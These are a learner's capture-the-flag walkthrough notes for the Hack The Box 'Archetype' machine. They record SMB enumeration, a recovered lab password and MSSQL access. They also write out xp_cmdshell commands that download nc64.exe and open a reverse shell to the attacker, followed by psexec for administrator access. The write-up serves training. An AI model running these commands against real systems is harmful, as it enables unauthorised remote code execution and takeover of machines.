# Archetype

Task 1**Hint**

Which TCP port is hosting a database server?

1433

```powershell
nmap -A <target IP>
```

![VirtualBox_Parrot HTB_18_11_2026_09_04_27.png](Archetype/c282e7ad-6109-40de-ac86-b7babbe4dd96.png)

Task 2**Hint**

What is the name of the non-Administrative share available over SMB?

backups

![VirtualBox_Parrot HTB_18_11_2026_09_12_53.png](Archetype/d15969c6-a312-4451-ab28-0e9370df1bac.png)

Task 3**Hint**

What is the password identified in the file on the SMB share?

M3g4c0rp123

![VirtualBox_Parrot HTB_18_11_2026_09_19_28.png](Archetype/1eb44395-6129-4a7a-8344-12908298112e.png)

<aside>
💡

dir =ls but the machine is the windows so we need to use dir 

</aside>

![VirtualBox_Parrot HTB_18_11_2026_09_31_11.png](Archetype/e29265e0-647c-4ce7-8ae6-8bc5b3b49cd4.png)

Task 4**Hint**

What script from Impacket collection can be used in order to establish an authenticated connection to a Microsoft SQL Server?

[mssqlclient.py](http://mssqlclient.py/)

![VirtualBox_Parrot HTB_18_11_2026_10_24_52.png](Archetype/d92b3513-0908-4f42-95ec-fdfd481fe629.png)

setting the environmental 

![VirtualBox_Parrot HTB_18_11_2026_10_43_40.png](Archetype/614b5196-2228-4653-9a53-556bafce5430.png)

Get a reverse shell

```powershell
sudo python3 -m http.server 80
sudo nc -lvnp 443
xp_cmdshell "powershell -c cd C:\\\\Users\\\\sql_svc\\\\Downloads; wget <http://<tun 0>/nc64.exe> -outfile nc64.exe"
xp_cmdshell "powershell -c cd C:\\\\Users\\\\sql_svc\\\\Downloads; .\\\\nc64.exe -e cmd.exe <tun 0> 443"
```

![VirtualBox_Parrot HTB_18_11_2026_11_11_40.png](Archetype/25f6e57f-f386-463e-9b25-8fd91ad5f581.png)

and you can use winpeas or directly use this shell in investigate

![VirtualBox_Parrot HTB_18_11_2026_11_32_30.png](Archetype/dfaee40d-8810-4b2f-8b32-00c206c4836a.png)

Now use psexec from impacket 

python3 [psexec.py](http://psexec.py) administrator@<target IP>

![VirtualBox_Parrot HTB_18_11_2026_11_54_02.png](Archetype/799f9fd1-28ec-4701-9590-72fa0b516519.png)

---

now root.txt had display in psexec shell 

<aside>
💡

**`psexec.py` is a Python script from the Impacket toolkit that lets you run commands and get an interactive shell on a remote Windows machine from Linux or macOS.**

It replicates Microsoft's Sysinternals `PsExec` over SMB and RPC by:

- Authenticating with valid admin credentials or password hashes (pass-the-hash).
- Uploading a temporary service executable to the `ADMIN$` share.
- Creating and starting a Windows service to execute your commands and stream the output back to your terminal.
</aside>